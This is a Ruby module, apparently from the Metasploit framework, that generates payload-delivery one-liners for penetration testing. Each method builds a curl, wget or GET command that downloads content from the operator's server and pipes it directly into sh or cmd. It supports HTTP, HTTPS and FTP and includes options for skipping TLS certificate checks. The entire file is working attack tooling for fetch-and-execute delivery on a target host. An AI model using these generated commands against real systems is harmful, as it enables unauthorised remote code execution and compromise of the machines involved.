module Msf
  ###
  #
  # Common library for pipe-enabled fetch payloads
  #
  ###
  module Payload::Adapter::Fetch::Pipe
    def _download_pipe(uripath)
      "#{srvnetloc}/#{uripath}"
    end

    def pipe_supported_binaries
      # this is going to expand when we add psh support
      return %w[CURL] if windows?

      %w[WGET CURL GET]
    end

    def generate_pipe_command(uri)
      case datastore['FETCH_COMMAND'].upcase
      when 'WGET'
        return _generate_wget_pipe(uri)
      when 'CURL'
        return _generate_curl_pipe(uri)
      when 'GET'
        return _generate_get_pipe(uri)
      else
        fail_with(Msf::Module::Failure::BadConfig, "Unsupported binary selected for FETCH_PIPE option: #{datastore['FETCH_COMMAND']}, must be one of #{pipe_supported_binaries}.")
      end
    end

    def _generate_curl_pipe(uri)
      execute_cmd = windows? ? 'cmd' : 'sh'
      case fetch_protocol
      when 'HTTP'
        return "curl -s http://#{_download_pipe(uri)}|#{execute_cmd}"
      when 'HTTPS'
        # -k/--insecure disables TLS certificate verification. Only add it when
        # the operator has not asked for the certificate to be checked, so the
        # FETCH_PIPE curl path honors FETCH_CHECK_CERT like the non-pipe curl
        # path and the GET/TNFTP commands already do.
        curl_opts = datastore['FETCH_CHECK_CERT'] ? '-s' : '-sk'
        return "curl #{curl_opts} https://#{_download_pipe(uri)}|#{execute_cmd}"
      else
        fail_with(Msf::Module::Failure::BadConfig, "Unsupported protocol: #{fetch_protocol.inspect}")
      end
    end

    def _generate_wget_pipe(uri)
      case fetch_protocol
      when 'HTTPS'
        # --no-check-certificate disables TLS certificate verification; only add
        # it when FETCH_CHECK_CERT is false, so the FETCH_PIPE wget path honors
        # the option like the non-pipe wget path and the curl paths do.
        wget_opts = datastore['FETCH_CHECK_CERT'] ? '' : '--no-check-certificate '
        return "wget #{wget_opts}-qO- https://#{_download_pipe(uri)}|sh"
      when 'HTTP'
        return "wget -qO- http://#{_download_pipe(uri)}|sh"
      else
        fail_with(Msf::Module::Failure::BadConfig, "Unsupported protocol: #{fetch_protocol.inspect}")
      end
    end

    # Builds a GET command that streams a served command directly into a shell.
    #
    # @return [String] The GET pipe command.
    def _generate_get_pipe(uri)
      # Specifying the method (-m GET) is necessary on OSX
      execute_cmd = windows? ? 'cmd' : 'sh'
      case fetch_protocol
      when 'HTTP'
        return "GET -m GET http://#{_download_pipe(uri)}|#{execute_cmd}"
      when 'HTTPS'
        # There is no way to disable cert check in GET ...
        print_error('GET binary does not support insecure mode')
        fail_with(Msf::Module::Failure::BadConfig, 'FETCH_CHECK_CERT must be true when using GET')
        return "GET -m GET https://#{_download_pipe(uri)}|#{execute_cmd}"
      when 'FTP'
        return "GET ftp://#{_download_pipe(uri)}|#{execute_cmd}"
      else
        fail_with(Msf::Module::Failure::BadConfig, "Unsupported protocol: #{fetch_protocol.inspect}")
      end
    end
  end
end
